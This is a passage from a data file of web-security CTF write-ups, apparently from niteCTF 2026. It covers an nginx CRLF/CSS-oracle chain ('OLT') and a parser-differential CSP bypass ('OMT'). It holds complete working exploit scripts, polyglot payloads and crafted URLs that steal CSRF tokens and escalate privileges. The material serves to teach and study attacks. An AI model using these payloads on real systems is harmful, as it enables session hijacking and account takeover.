scope such lookups to a trusted container, or\n  take the first element, not the last.\n- An allowlist sanitizer is only as strong as its attribute policy:\n  stripping {{javascript:}} hrefs while leaving {{class}} and other {{href}}\n  values untouched still allows arbitrary same-origin paths to be injected,\n  which is enough if the app also exposes a same-origin open proxy.\n- CSP applied conditionally by MIME type creates a gap: an endpoint that\n  proxies arbitrary upstream content (and upstream content-type) can be\n  used to serve attacker-controlled script or worker code with **no CSP at\n  all**, even though every \"real\" HTML page on the site is protected.\n- A service worker registered on a broad scope ({{/}}) via a same-origin\n  proxy is a powerful, persistent primitive — it survives across\n  navigations and runs even on {{install}}/{{activate}} before any page fetch\n  occurs, so exfiltration doesn't need to wait for a specific navigation\n  event.\n- {{SameSite=Lax}} cookies do not protect against same-origin requests made\n  by a malicious service worker; scope and origin, not cookie SameSite\n  policy, are the relevant boundary here.\n\n## References\n\n- Service Worker lifecycle and scope resolution (MDN).\n- oEmbed discovery and response format, used as the injection vector for\n  the preview HTML."
  },
   {
    "id": "olt",
    "title": "OLT",
    "cat": "web",
    "sub": "Injection",
    "diff": "Advanced",
    "type": "Writeup",
    "origin": "Original",
    "date": "2026-12-17",
    "tags": [
      "crlf-injection",
      "css-injection",
      "has-selector",
      "session-fixation",
      "connection-pool-side-channel",
      "csrf-leak",
      "nitectf-2026"
    ],
    "desc": "Chained an nginx CRLF header-splitting bug for script execution, a cookie-path session fixation to redirect the admin's /theme.css to attacker-controlled CSS, a `:has()`-based CSS injection to test CSRF-token prefixes, and Chrome's 6-connections-per-host limit as a boolean side channel to binary-search the admin's CSRF token and self-promote to the agent role.",
    "event": "niteCTF 2026",
    "credit": "miauzxw",
    "creditUrl": "https://github.com/miauzxw/nitectf-2026/blob/main/olt.md",
    "objectives": [
      "How CRLF characters surviving URL decoding in an nginx regex capture group can split a response's headers mid-value, turning a declared download into a same-origin HTML page with none of its intended security headers",
      "How image-type sniffing that only checks leading bytes lets an HTML/JS payload hide inside a file that passes as an image",
      "How a `Domain=`/`Path=`-scoped cookie under a shared registrable domain can shadow a legitimate session for one specific path only (session fixation without ever needing the victim's real session ID)",
      "How a narrow CSS sanitizer blacklist (no `{`) still permits attacker-controlled nested rules, and how `:has()` turns that into a conditional-selector oracle over page content (e.g. a CSRF token in a `<meta>`)",
      "How a browser's per-origin connection limit (6 in Chromium) can serve as a binary covert channel when direct network exfiltration is blocked by CSP, and how to turn that into a character-by-character binary search of a secret"
    ],
    "prereqs": [
      "Comfortable reading nginx location/regex configs and understanding header-parsing boundaries",
      "Familiarity with cookie scoping rules (Domain, Path) and how browsers order same-name cookies",
      "Understanding of CSS selectors (`:has()`) and why `background-image: url(...)` triggers a network request",
      "Basic grasp of binary search and timing/side-channel exfiltration techniques"
    ],
    "refs": [
      {
        "t": "CRLF injection / HTTP response splitting",
        "u": "https://owasp.org/www-community/attacks/HTTP_Response_Splitting",
        "k": "Background on header injection via unsanitized CRLF sequences"
      },
      {
        "t": "CSS `:has()` selector",
        "u": "https://developer.mozilla.org/en-US/docs/Web/CSS/:has",
        "k": "The relational selector used to build the conditional oracle"
      }
    ],
    "related": [
      "header-injection-family",
      "css-exfiltration-family",
      "side-channel-family",
      "csrf-token-theft-family"
    ],
    "body": "## Challenge description\n\nFull docker-compose handout: nginx 1.31 in front of two same-site hosts —\n{{helpdesk.tessera.test}} (the Express app) and {{files.tessera.test}} (file\nattachments) — plus Redis and a Puppeteer-driven review bot. The flag sits\nat {{/staff/vault}}, visible only to {{admin}} or {{agent}} roles. {{agent}} is a\nrole only the admin can grant, via {{POST /staff/members}} carrying his\nsession's CSRF token.\n\nThe bot's behavior: logs in as admin, opens a submitted link (which must\npoint at {{helpdesk}} or {{files}}), stays on it for 75 s, and auto-closes any\npopup it opens after 3 s — a constraint that becomes central later.\n\n## Initial analysis\n\nAttachments are served directly by nginx (no Express in front). At\n{{nginx/tessera.conf:29-31}}, the filename is copied straight from the URL\ninto a response header:\n\n~~~nginx\nlocation ~ \"^/(?<fid>[a-f0-9]{32})/(?<fname>[^/]+)$\" {\n    alias /srv/files/$fid;\n    add_header Content-Disposition 'inline; filename=\"$fname\"' always;\n    add_header Content-Security-Policy \"default-src 'none'; img-src 'self'; style-src 'unsafe-inline'; sandbox\" always;\n    add_header X-Content-Type-Options nosniff always;\n~~~\n\n{{$fname}} is captured **after** nginx URL-decodes the path, so a literal\n{{%0d%0a}} in the filename becomes a real CRLF sequence inside the\n{{Content-Disposition}} header value. {{Content-Type}} is derived separately\nfrom the URL's trailing extension. Combining both: a filename ending in\n{{a%0d%0a%0d%0a.html}} terminates the {{Content-Disposition}} header mid-value,\nand the blank line that follows pushes the CSP (with its {{sandbox}}\ndirective) and {{X-Content-Type-Options: nosniff}} into the response\n**body** instead of the header block — leaving an HTML response with\n**zero** effective security headers.\n\nFor the file content itself: the server's image-type sniffing ({{sniffImage}})\nonly inspects the leading bytes, nothing after — so a file starting with\n{{GIF89a}} followed by {{<script>...</script>}} still passes as a GIF. One\npractical snag: {{Content-Length}} still reflects the *original* full file\nsize, so the tail of the injected script was getting truncated; padding the\nfile with ~1200 bytes of filler fixed that.\n\nBoth hosts share the registrable domain {{tessera.test}} — same site — so a\ncookie set with {{Domain=tessera.test}} from {{files}} is also sent to\n{{helpdesk}}.\n\n## Dead ends\n\n- Direct exfiltration the \"classic\" way (an {{<img src=https://attacker/...>}}\n  or a {{fetch()}} to an attacker server) is dead on {{helpdesk}}: its CSP is\n  {{img-src 'self'}}, so no cross-origin URL loads from CSS or HTML there.\n- The only same-origin endpoint usable as a timing probe on {{helpdesk}} is\n  {{/api/live/poll?timeout=30000}} — a long-poll that holds the connection\n  open for up to 30 s — so exfil had to be built around connection\n  behavior, not content.\n\n## Technical analysis\n\n**CSS injection surface.** Every authenticated {{helpdesk}} page pulls\n{{/theme.css}}, generated per-session from that session's stored theme\n({{server.js:339}}, {{views.js:149}}):\n\n~~~js\nexports.themeCss = t => `.topbar { background-color: ${t.primary} }\n.topbar a, .topbar .linkish { color: ${t.onPrimary} }\n~~~\n\nThe sanitizer ({{cleanTheme}}, {{server.js:134}}) blacklists only {{}}}, {{<}}, and\n{{\\}}. Critically, {{{}} is **not** blocked — so a value for {{primary}} can open\nits own nested rule, and the template literal's own trailing {{}}} closes it\nfor the attacker, yielding one free, fully-attacker-controlled CSS rule per\ntheme key.\n\n**What's worth reading with CSS.** The CSRF token sits in a {{<meta>}} tag on\nevery page ({{views.js:21}}): {{<meta name=\"csrf-token\" content=\"...\">}}. CSS\n{{:has()}} lets a selector's *match* depend on that meta's {{content}} prefix,\ngiving a boolean \"does the token start with X\" oracle:\n\n~~~css\n#1f3b57; html:has(meta[name=csrf-token][content^=\"a0\"], meta[name=csrf-token][content^=\"a1\"], ...) & { background-image: url(/api/live/poll?timeout=6000&n=1&k=0), url(...), ... /* 6 urls */ }\n~~~\n\nIf the token matches one of the tested prefixes, the rule fires and 6\nlong-poll requests start as {{background-image}} loads — all competing for\nthe same origin's connection pool.\n\n**The side channel.** Chromium limits each origin to **6** concurrent\nsockets. If the CSS oracle fires, those 6 long-polls saturate {{helpdesk}}'s\nconnection budget; a separate set of lightweight no-cors probes to\n{{files.tessera.test/static/favicon.svg}} (which complete almost instantly,\neven though Helmet's {{Cross-Origin-Resource-Policy: same-origin}} makes them\nreject — a rejection still resolves, which is enough as a timing signal)\nwill or won't return in time depending on whether the host is jammed. The\noracle was verified first against the docker bot directly — with and\nwithout the fixation cookie — writing the probe-completion count into the\ntheme: {{6}} when all probes returned (no match / not jammed), {{0}} when every\nprobe stalled (match / jammed).\n\n**Getting the admin's token into that oracle (session fixation).** The\ninjected script's first move is to plant a cookie scoped as narrowly as\npossible:\n\n~~~js\ndocument.cookie = `tessera_sid=${SID}; Domain=tessera.test; Path=/theme.css`;\n~~~\n\nChrome sends the **longest matching path** cookie first when two same-name\ncookies both apply, and {{express-session}} only reads the first\n{{tessera_sid}} it encounters. So the admin's normal session cookie (scoped\nbroadly) still serves every real page — his own CSRF token, his own\nidentity — but requests specifically for {{/theme.css}} pick up the\nattacker's planted session instead. The admin never needs to leak his real\nsession ID; his browser is tricked into fetching the CSS for the\n*attacker's* theme while browsing as himself everywhere else, and each\nround of the oracle rewrites that theme via the attacker's own authenticated\n{{PUT /api/v1/theme}} (also reachable cross-origin thanks to a permissive\n{{cors()}} config at {{server.js:64,77}} keyed on the attacker's own API\ntoken).\n\n**Binary search.** The CSRF token is 32 hex characters. Binary search over\na 16-symbol alphabet costs 4 queries (popups) per character — 128 total.\nEach round: push a new theme (new prefix set) via the API, {{window.open}} a\nlightweight admin page ({{/tickets/new}}), wait, measure saturation, close the\npopup, repeat — all constrained to finish within the bot's 3 s popup-kill\nand 75 s total page lifetime.\n\n## Solution\n\n1. Confirm the nginx CRLF split directly against the handout, with a file\n   starting {{GIF89a}}:\n\n   ~~~text\n   curl -s -i --noproxy '*' -H 'Host: files.tessera.test' \\\n     \"http://127.0.0.1:18081/0123456789abcdef0123456789abcdef/a%0d%0a%0d%0a.html\" | head -c 600 | cat -A | head -20\n   ~~~\n\n   confirming the blank line lands right after {{filename=\"a}}, pushing the\n   CSP and {{nosniff}} into the body — Chrome then treats the response as\n   {{text/html}} on {{files.tessera.test}} with no CSP at all.\n\n2. Build the payload script with three placeholders to fill in\n   ({{__TOKEN__}}, {{__SID__}}, {{__USER__}}), implementing: the cookie-path\n   fixation, the per-round theme/CSS oracle, the saturation probe, and the\n   binary search driver. Timings are read back through the URL fragment\n   ({{location.hash}}) since two independent clocks constrain the attack: the\n   popup must live long enough for each measurement but gets killed by the\n   bot at 3 s, and the whole script must finish inside the bot's 75 s\n   window.\n\n~~~js\n(async () => {\n  const H = \"http://helpdesk.tessera.test\";\n  const TOKEN = \"__TOKEN__\";\n  const SID = \"__SID__\";\n  const USER = \"__USER__\";\n  const HEX = \"0123456789abcdef\";\n  const Q = new URLSearchParams(location.hash.slice(1));\n  const OPEN_WAIT = +(Q.get(\"ow\") || 350);\n  const PROBE_WAIT = +(Q.get(\"pw\") || 200);\n  const CLOSE_WAIT = +(Q.get(\"cw\") || 120);\n  const PAGE = Q.get(\"pg\") || \"/tickets/new\";\n  const S = ms => new Promise(r => setTimeout(r, ms));\n  const F = u => fetch(u, { mode: \"no-cors\", credentials: \"include\" }).then(() => 1, () => 1);\n  const log = [];\n  const t0 = performance.now();\n  const report = async extra => {\n    try {\n      await fetch(H + \"/api/v1/theme\", {\n        method: \"PUT\",\n        headers: { \"Authorization\": \"Bearer \" + TOKEN, \"Content-Type\": \"application/json\" },\n        body: JSON.stringify({ heading: \"x \" + extra }),\n      });\n    } catch (e) {}\n  };\n  let nonce = 0;\n  const setTheme = async prefixes => {\n    nonce++;\n    const sel = prefixes.map(p => `meta[name=csrf-token][content^=\"${p}\"]`).join(\", \");\n    const urls = Array.from({ length: 6 }, (_, k) => `url(/api/live/poll?timeout=6000&n=${nonce}&k=${k})`).join(\", \");\n    const primary = `#1f3b57; html:has(${sel}) & { background-image: ${urls}`;\n    await fetch(H + \"/api/v1/theme\", {\n      method: \"PUT\",\n      headers: { \"Authorization\": \"Bearer \" + TOKEN, \"Content-Type\": \"application/json\" },\n      body: JSON.stringify({ primary }),\n    });\n  };\n  const saturated = async () => {\n    const ok = await Promise.all(Array.from({ length: 6 }, () => Promise.race([F(H + \"/static/favicon.svg?r=\" + Math.random()), S(PROBE_WAIT).then(() => 0)])));\n    return ok.reduce((a, b) => a + b, 0) === 0;\n  };\n  const measure = async prefixes => {\n    await setTheme(prefixes);\n    const w = window.open(H + PAGE, \"m\" + nonce);\n    await S(OPEN_WAIT);\n    const s = await saturated();\n    w && w.close();\n    await S(CLOSE_WAIT);\n    return s;\n  };\n  try {\n    document.cookie = `tessera_sid=${SID}; Domain=tessera.test; Path=/theme.css`;\n    let known = \"\";\n    for (let i = 0; i < 32; i++) {\n      let cand = HEX.split(\"\");\n      while (cand.length > 1) {\n        const half = cand.slice(0, cand.length >> 1);\n        cand = (await measure(half.map(c => known + c))) ? half : cand.slice(half.length);\n      }\n      known += cand[0];\n      log.push(known.length + \":\" + Math.round(performance.now() - t0));\n    }\n    const body = new URLSearchParams({ username: USER, role: \"agent\", _csrf: known });\n    await fetch(H + \"/staff/members\", { method: \"POST\", mode: \"no-cors\", credentials: \"include\", body }).catch(() => {});\n    document.cookie = `tessera_sid=; Domain=tessera.test; Path=/theme.css; Max-Age=0`;\n    await report(\"csrf=\" + known + \" ms=\" + Math.round(performance.now() - t0));\n  } catch (e) {\n    await report(\"err \" + e + \" \" + log.join(\",\"));\n  }\n})();\n~~~\n\n3. Once all 32 hex characters are known, fire {{POST /staff/members}} with\n   the recovered {{_csrf}} value, {{username}} set to the attacker's own\n   account, and {{role: \"agent\"}}. A urlencoded body sent with `mode:\n   \"no-cors\"` is a CORS \"simple request\", so it's allowed to fire even\n   cross-origin; since {{files}} and {{helpdesk}} are same-site, the admin's\n   {{SameSite=Lax}} cookie rides along. The response can't be read (blocked\n   by CORP), but it doesn't need to be — the role change happens\n   server-side regardless.\n\n4. End-to-end reproduction:\n   - Register an account, log in, grab the API token from Settings (the\n     same theme fields the script rewrites).\n   - Obtain a {{tessera_sid}} for the attacker's own session — it's\n     {{HttpOnly}}, so either read it via a second terminal login or devtools;\n     the two sessions (browser + terminal) coexist fine.\n   - Fill {{__TOKEN__}}, {{__SID__}}, {{__USER__}} into the script, wrap it as\n     {{GIF89a<script>...</script>}} plus ~1200 bytes of padding, save as\n     {{shot.gif}}, and attach it as a screenshot on a new support ticket.\n   - The ticket's \"Escalate\" action comes prefilled with\n     {{http://files.tessera.test/<fid>/shot.gif}} — replace the filename\n     with the CRLF variant and append the timing params as a fragment:\n\n     ~~~text\n     http://files.tessera.test/672637c3a22b4d2f33f421fd2c0ed8e0/a%0d%0a%0d%0a.html#ow=250&pw=150&cw=70\n     ~~~\n\n   - Escalate the ticket so the bot opens the link.\n\n## Flag / proof\n\nProgress can be watched live via the attacker's own {{/api/v1/me}}, since\neach round writes the growing prefix into the theme. ~30 s in (24 of 32\nhex chars known):\n\n~~~json\n{\"username\":\"miau\",\"role\":\"customer\",\"theme\":{\"primary\":\"#1f3b57; html:has(meta[name=csrf-token][content^=\\\"b0496c65e1191a08f5f8d358\\\"], meta[name=csrf-token][content^=\\\"b0496c65e1191a08f5f8d359\\\"]) & { background-image: url(/api/live/poll?timeout=600...\n~~~\n\n~~~text\n~20 s later, complete:\n{\"username\":\"miau\",\"role\":\"agent\",\"theme\":{\"primary\":\"#1f3b57\",\"onPrimary\":\"#ffffff\",\"accent\":\"#2a7ab0\",\"surface\":\"#ffffff\",\"border\":\"#d5dde6\",\"heading\":\"x csrf=b0496c65e1191a08f5f8d35b94914242 ms=59899\"}}\n~~~\n\nWith {{role: \"agent\"}} confirmed, {{/staff/vault}} opened and returned the flag\n(\"Tessera break-glass credential\").\n\n## Lessons learned\n\n- Never pass a URL-decoded path segment directly into a response header\n  value — CRLF sequences that survive decoding can split headers mid-value\n  and move trailing, security-critical headers (CSP, {{nosniff}}) into the\n  response body entirely.\n- Content/MIME-type sniffing based solely on leading bytes is trivially\n  bypassed by polyglot files; combine it with a {{Content-Type}} that matches\n  the actual served bytes, not just a prefix check.\n- A CSS value sanitizer must blacklist {{{}} as aggressively as {{}}} — allowing\n  one but not the other still permits attacker-controlled nested rules.\n- {{:has()}} plus any network-triggering CSS property ({{background-image}},\n  {{url()}}) is a generalizable exfiltration primitive for any DOM content a\n  selector can target, including secrets embedded in meta tags.\n- Browser connection-pool limits (6 per origin in Chromium) are a real,\n  usable covert channel when CSP blocks conventional cross-origin\n  exfiltration — a resource-starvation oracle doesn't need {{connect-src}}\n  at all.\n- Cookie scoping by {{Path}} lets an attacker shadow a legitimate session for\n  one specific sub-resource (here, a shared CSS endpoint) without ever\n  obtaining the victim's actual session identifier — a form of fixation\n  that's easy to miss when reasoning only about {{Domain}}.\n\n## References\n\n- OWASP guidance on HTTP response splitting / CRLF injection.\n- MDN reference for the CSS {{:has()}} relational selector."
  },
  {
    "id": "omt",
    "title": "OMT",
    "cat": "web",
    "sub": "Web Fundamentals",
    "diff": "Advanced",
    "type": "Writeup",
    "origin": "Original",
    "date": "2026-12-17",
    "tags": [
      "parser-differential",
      "select-xmp",
      "strict-dynamic",
      "adoption-agency-algorithm",
      "session-fixation",
      "history-navigation-leak",
      "nitectf-2026"
    ],
    "desc": "Exploited a parser differential between parse5 (server-side validation) and Chrome's customizable-select implementation to smuggle a script past an HTML allowlist, then used the HTML adoption agency algorithm to make Chrome's own strict-dynamic CSP treat a parser-inserted script as non-parser-inserted, before chaining cross-subdomain cookie fixation and a History API navigation-event leak to recover the archivist's CSRF token and hourly shift code.",
    "event": "niteCTF 2026",
    "credit": "miauzxw",
    "creditUrl": "https://github.com/miauzxw/nitectf-2026/blob/main/omt.md",
    "objectives": [
      "How a sanitizer built on one HTML parser (parse5/jsdom) can diverge from a real browser's parser (Chrome's customizable `<select>`/`<xmp>` handling) in ways that let disallowed markup reach the DOM unflagged",
      "How Chrome's CSP enforcement decides \"parser-inserted\" per script element, and how the DOM adoption agency algorithm can detach and reattach an element mid-parse so that a second `PrepareScript` call runs with that flag cleared",
      "How a `Domain=`/`Path=`-scoped cookie set from a subdomain can fixate a victim's session for one specific path, without ever learning the victim's real session ID",
      "How the History/Navigation API's `navigate` event can leak a same-site, previously-visited URL even when `Referrer-Policy: no-referrer` and nulled `navigation.entries()[i].url` otherwise hide it",
      "How to split an attack into two independent \"submission\" rounds when a required secret only lives for a limited window (here, an hourly shift code) and can't be captured and used within a single page lifetime"
    ],
    "prereqs": [
      "Comfortable reading Chromium source (`third_party/blink/renderer/core/...`) to verify exact CSP/script-loader behavior",
      "Familiarity with HTML5 parsing internals: the tokenizer, RAWTEXT state, and the adoption agency algorithm",
      "Understanding of CSP `strict-dynamic` and what \"parser-inserted\" means for inline script execution",
      "Familiarity with cookie scoping (`Domain`, `Path`) and the Navigation API (`navigation.addEventListener('navigate', ...)`, `history.go()`)"
    ],
    "refs": [
      {
        "t": "CSP3 strict-dynamic and parser-inserted script semantics",
        "u": "https://www.w3.org/TR/CSP3/#strict-dynamic-usage",
        "k": "Defines when an inline script is exempted from nonce/hash checks under strict-dynamic"
      },
      {
        "t": "HTML Standard, adoption agency algorithm",
        "u": "https://html.spec.whatwg.org/multipage/parsing.html#adoption-agency-algorithm",
        "k": "The parser algorithm whose node reinsertion step is abused here"
      },
      {
        "t": "Navigation API",
        "u": "https://developer.mozilla.org/en-US/docs/Web/API/Navigation_API",
        "k": "Background on the navigate event and traverse navigations used for the shift-code leak"
      }
    ],
    "related": [
      "parser-differential-family",
      "csp-bypass-family",
      "session-fixation-family",
      "navigation-api-leak-family"
    ],
    "body": "## Challenge description\n\nPalimpsest: an app where notes are written in HTML. Anything sent to the\n\"archive desk\" is opened by an \"archivist\" bot inside an iframe served from\na {{render.<host>}} subdomain. The flag is an escrow key, readable only by\nthe archivist role, and even the archivist needs both a valid CSRF token\n**and** an hourly \"shift\" code to retrieve it.\n\n~~~js\napp.get('/api/desk/escrow', asyncRoute(async (req, res) => {\n  if (!req.user || req.user.role !== 'archivist') return res.status(404).json({ error: 'not_found' });\n  if (!tokensMatch(req.get('x-csrf-token'), req.session.csrf)) return res.status(403).json({ error: 'invalid_csrf' });\n  if (!tokensMatch(req.get('x-desk-shift'), req.session.shift)) return res.status(403).json({ error: 'shift_required' });\n  await redis.lPush('audit:escrow', JSON.stringify({ by: req.user.name, shift: req.session.shift, ts: Date.now() }));\n  await redis.lTrim('audit:escrow', 0, 199);\n  res.json({ key: ESCROW_KEY, holder: req.user.name });\n}));\n~~~\n\n## Initial analysis\n\nThe shift code is set at archivist login and the **only** place it's ever\nexposed is the post-login redirect URL:\n\n~~~js\ncurrentShift().then(shift => {\n  req.session.shift = shift.code;\n  req.session.shiftStarted = shift.started;\n  res.redirect(next === '/notes' ? `/desk?shift=${shift.code}` : next);\n~~~\n\n({{desk.js}} reads it back out of {{location.search}} client-side.) In\n{{bot/bot.js}}, the bot logs in as archivist — landing on {{/desk?shift=<code>}}\n— then spends 10 s on {{/desk/<sid>}}, the review page, which iframes the\nsubmitted note:\n\n~~~html\n<iframe id=\"submission\" class=\"paper-frame\" src=\"${esc(viewer)}\" sandbox=\"allow-scripts allow-same-origin\" referrerpolicy=\"no-referrer\" title=\"Submission\"></iframe>\n~~~\n\nwhere {{viewer}} is {{${req.protocol}://render.${req.get('host')}/v/<token>}} —\na **different origin** from the main app. Both this viewer and the note\n\"print view\" ({{/notes/:id/print}}) drop the note body raw into the page:\n\n~~~js\nexports.paper = note => `<header class=\"paper-head\"><h1>${esc(note.title)}</h1><p class=\"byline\">${esc(note.owner)} · ${stamp(note.updated)}</p></header><div class=\"prose paper-body\">${note.body}</div>`;\n~~~\n\nCSP is identical everywhere: nonce + {{strict-dynamic}}.\n\n## Dead ends\n\nNothing explicitly documented as wasted effort beyond the research path\nitself — the write-up moves directly from validator analysis to working\nexploit, though the CSP bypass condition required reading Chromium source\nat the bot's exact build (160.0.8166.0) rather than guessing from spec text\nalone, since the first naive injected {{<script>}} was correctly blocked:\n\n~~~html\n<select><xmp><!--</xmp></select><script>console.log('one more time '+document.domain)</script>--></select>\n~~~\n\nsaved fine, but the print view logged a CSP violation for it.\n\n## Technical analysis\n\n**The allowlist and its parser.** Every save goes through {{markup.js}}:\njsdom (backed by parse5 7.3.0) parses the body, appends a sentinel\n({{<hr data-end>}}) to detect unterminated tags/attributes/comments, then\nwalks the resulting tree and rejects any element or attribute not on an\nallowlist. Two blind spots matter:\n\n- The walker ({{inspect}}) only visits **elements** — it never opens\n  **comments** to inspect their contents.\n- Inside parse5's {{<select>}} handling, any start tag it doesn't recognize\n  as valid in that context is silently discarded, with the tokenizer state\n  left unchanged:\n\n  ~~~js\n  case html_js_1.TAG_ID.SCRIPT:\n  case html_js_1.TAG_ID.TEMPLATE: {\n      startTagInHead(p, token);\n      break;\n  }\n  default:\n  // Do nothing\n  ~~~\n\n**The parser differential.** Chrome 160 ships \"customizable select,\" which\nactually constructs an {{<xmp>}} element inside a {{<select>}} and switches the\ntokenizer to RAWTEXT for it. parse5 has no such behavior. So:\n\n~~~html\n<select><xmp><!--</xmp></select>PAYLOAD--></select>\n~~~\n\nis read two different ways:\n\n- **parse5**: no special {{<xmp>}} handling exists — it sees a literal\n  {{<!--}} and treats everything up to the next {{-->}} as a single HTML\n  comment (which {{inspect}} never opens), so the \"payload\" never gets\n  validated as markup at all.\n- **Chrome**: {{<xmp>}} really is entered, so {{<!--}} is just RAWTEXT content\n  inside it; {{</xmp>}} closes the {{xmp}} element; everything after that is\n  parsed as ordinary HTML — the payload executes as real markup. The only\n  constraint is the payload itself can't contain a literal {{-->}} (an\n  alternate form using {{<option title=\"}} instead of {{<!--}} works too, with\n  the matching constraint that the payload then can't contain a {{\"}}).\n\nThis alone gets a real {{<script>}} (or any disallowed element) into the DOM\non Chrome while parse5 — and thus the validator — sees only a harmless\ncomment.\n\n**Getting past CSP's strict-dynamic.** A plain injected {{<script>}} still\ngets blocked, because CSP's {{strict-dynamic}} only exempts inline scripts\nthat are **not parser-inserted**. Reading the exact Chromium source at the\nbot's build pinned the precise condition\n({{csp_directive_list.cc:772}}):\n\n~~~cpp\nauto* html_script_element = DynamicTo<HTMLScriptElement>(element);\nif (html_script_element &&\n    (inline_type == ContentSecurityPolicy::InlineType::kScript ||\n     inline_type ==\n         ContentSecurityPolicy::InlineType::kScriptSpeculationRules) &&\n    !html_script_element->Loader()->IsParserInserted() &&\n    CSPDirectiveListAllowDynamic(csp, type)) {\n  return true;\n}\n~~~\n\nUnder {{strict-dynamic}}, an inline script with no nonce still runs as long\nas it is *not* flagged parser-inserted — regardless of who actually created\nit. Checking {{script_loader.cc}} revealed that flag can be **cleared** by\nthe parser itself:\n\n~~~cpp\nbool was_parser_inserted = parser_inserted_;\n\nparser_inserted_ = false;\nif (!element_->HasSourceAttribute() && source_text.empty()) {\n  return nullptr;\n}\n\nif (!element_->IsConnected()) {\n  return nullptr;\n}\n~~~\n\n{{PrepareScript}} clears {{parser_inserted_}} unconditionally at the top, and\nonly restores related start-execution state further down, *after* a type\ncheck. If the element has no source text yet, or isn't currently connected\nto the document, the function bails out early — before that restoration —\nleaving the script marked as never-started and no longer parser-inserted.\nIf the same element gets connected to the document **later**,\n{{DidNotifySubtreeInsertionsToDocument}} calls {{PrepareScript}} a second time —\nand this time, with the parser-inserted flag gone, {{strict-dynamic}} lets it\nrun.\n\n## Solution\n\n### Getting a script prepared twice\n\nThe goal: a {{<script>}} that the parser first \"prepares\" while detached from\nthe document, then reattaches on its own via normal parsing — triggering a\nsecond {{PrepareScript}} call under different conditions. This markup\nachieves it:\n\n~~~html\n<select><button><selectedcontent><b><option>Z</option><div><script>JS</script></b></selectedcontent></button></select>\n~~~\n\n- The {{<option>}} parses inside {{<selectedcontent>}}, which is still inside\n  the {{<select>}}. Per {{html_selected_content_element.cc:85}}, the select\n  copies the option's content into {{selectedcontent}} via\n  {{CloneOptionChildrenForSelectedContent}}, then calls {{ReplaceChildren}} —\n  which **wipes** the existing children of {{selectedcontent}}, including the\n  still-open {{<b>}} the parser has on its open-elements stack. That {{<b>}} is\n  now detached from the document, but the parser keeps writing into it.\n- {{<div><script>}} lands inside that detached {{<b>}}. The {{</script>}} end tag\n  triggers the first {{PrepareScript}}: the element isn't connected, so it\n  returns early — script stays unstarted, and now unflagged as\n  parser-inserted.\n- The stray {{</b>}} then closes a formatting element in the wrong structural\n  place, invoking the HTML adoption agency algorithm: {{<div>}} becomes the\n  \"furthest block,\" {{<selectedcontent>}} (still connected) the \"common\n  ancestor.\" {{InsertAlreadyParsedChild}} ({{html_construction_site.cc:1102}})\n  reinserts the {{<div>}} back into the live document — reconnecting the\n  script. This triggers the **second** {{PrepareScript}} call, and this time\n  {{strict-dynamic}} allows it to run, CSP-clean.\n- One care point: the {{<option>}} must stay **outside** the {{<div>}} —\n  otherwise its own reinsertion re-triggers the selectedcontent clone and\n  wipes the {{<div>}} before the script gets a chance to execute.\n\nThe validator passes this markup (it only ever sees the comment-wrapped\nversion through the {{<xmp>}} differential), and on the print view it runs\nwith no CSP violation logged.\n\n### From the sandboxed viewer to the main origin\n\nIn the bot, this script executes inside the sandboxed {{render.<host>}}\niframe ({{sandbox=\"allow-scripts allow-same-origin\"}}, no\n{{allow-top-navigation}}, no {{allow-popups}}). The only channel out is\n{{review.js}}'s listener for a specific {{postMessage}} shape:\n{{{type:'open', href:'/notes/<16 hex>'}}}, which navigates the **top window**\nto that note. Normally {{/notes/:id}} is owner-only, and the bot authenticates\nas the archivist, not the attacker — but {{render.<host>}} is a subdomain of\n{{<host>}}, so the iframe's script can set a cookie scoped with\n{{Domain=<host>}}:\n\n~~~js\ndocument.cookie='psid=<my session>; Domain='+h.slice(7)+'; Path=/notes'\n~~~\n\nChrome sends the **longest matching path** cookie first; on any\n{{/notes/...}} request the header now carries {{psid=mine; psid=archivist}},\nand {{express-session}} picks the first value it reads — so the bot opens\n*the attacker's own* note B, authenticated as the attacker, while every\nother path ({{/desk}}, {{/api/...}}) still uses the archivist's real session\nuntouched.\n\nNote B's body gets inserted via {{innerHTML}} (so {{<script>}} tags inside it\nare inert there), but a {{<meta http-equiv=\"refresh\">}} inserted the same way\nstill fires in Chrome — redirecting the bot to the print view of note A,\nwhere the same {{<select>}}/{{<xmp>}}/adoption-agency trick fires again, this\ntime on the **main origin**, under the archivist's real session.\n\n### Recovering the CSRF token and shift code\n\n{{/notes/A/print}} renders under the attacker's fixated session, but a\n{{fetch('/desk')}} issued from that same page leaves with the **archivist's**\ncookie (since {{/desk}} isn't under the fixated {{/notes}} path) — and his CSRF\ntoken is right there in the response's {{<meta name=\"csrf-token\">}}.\n\nThe shift code is harder: it's still technically present in the tab's\nsession history ({{/desk?shift=...}}), but {{navigation.entries()}} returns a\nnull {{url}} for other-origin-looking or policy-restricted entries, and every\npage sends {{Referrer-Policy: no-referrer}}. The leak comes from\n{{history.go(-k)}}: triggering a back-traversal fires the Navigation API's\n{{navigate}} event, and {{e.destination.url}} is available **in clear** for a\n{{traverse}} navigation even when other leak paths are closed. There's no way\nto cancel the traversal itself, and the bot's back-forward cache restores\nthe page before a {{location.replace()}} issued from the handler can win the\nrace — but that's fine, since the shift code is shared across **all**\narchivist sessions for a full hour:\n\n~~~js\nasync function currentShift() {\n  const fresh = `${crypto.randomBytes(16).toString('hex')}:${Date.now()}`;\n  await redis.set('desk:shift', fresh, { NX: true, EX: 3600 });\n~~~\n\nSo the attack is split into **two independent submissions**:\n\n1. The first submission only leaks the shift code, posting it back as a\n   comment on the attacker's own note via a {{keepalive}} fetch (the\n   archivist can comment on any note through {{/api/notes/:id/comments}}).\n2. The second submission, created after reading that comment back, hardcodes\n   the now-known shift code and goes straight for\n   {{/api/desk/escrow}}.\n\nOne script serves both the viewer and the print-view stages, branching on\n{{location.hostname}}:\n\n~~~js\n(async()=>{const h=location.hostname;if(h.startsWith('render.')){document.cookie='psid=__PSID__; Domain='+h.slice(7)+'; Path=/notes';parent.postMessage({type:'open',href:'/notes/__B__'},'*');return}\nconst n=location.pathname.split('/')[2];const d=await(await fetch('/desk')).text();const c=d.match(/csrf-token. content=.([a-f0-9]+)/)[1];\nconst p=(t,k)=>fetch('/api/notes/'+n+'/comments',{method:'POST',keepalive:!!k,headers:{'x-csrf-token':c,'content-type':'application/json'},body:JSON.stringify({text:t})});\nconst s=new URLSearchParams(location.search).get('s')||'__S0__';\nif(s){const r=await fetch('/api/desk/escrow',{headers:{'x-csrf-token':c,'x-desk-shift':s}});await p('escrow '+await r.text());return}\nconst k=+(new 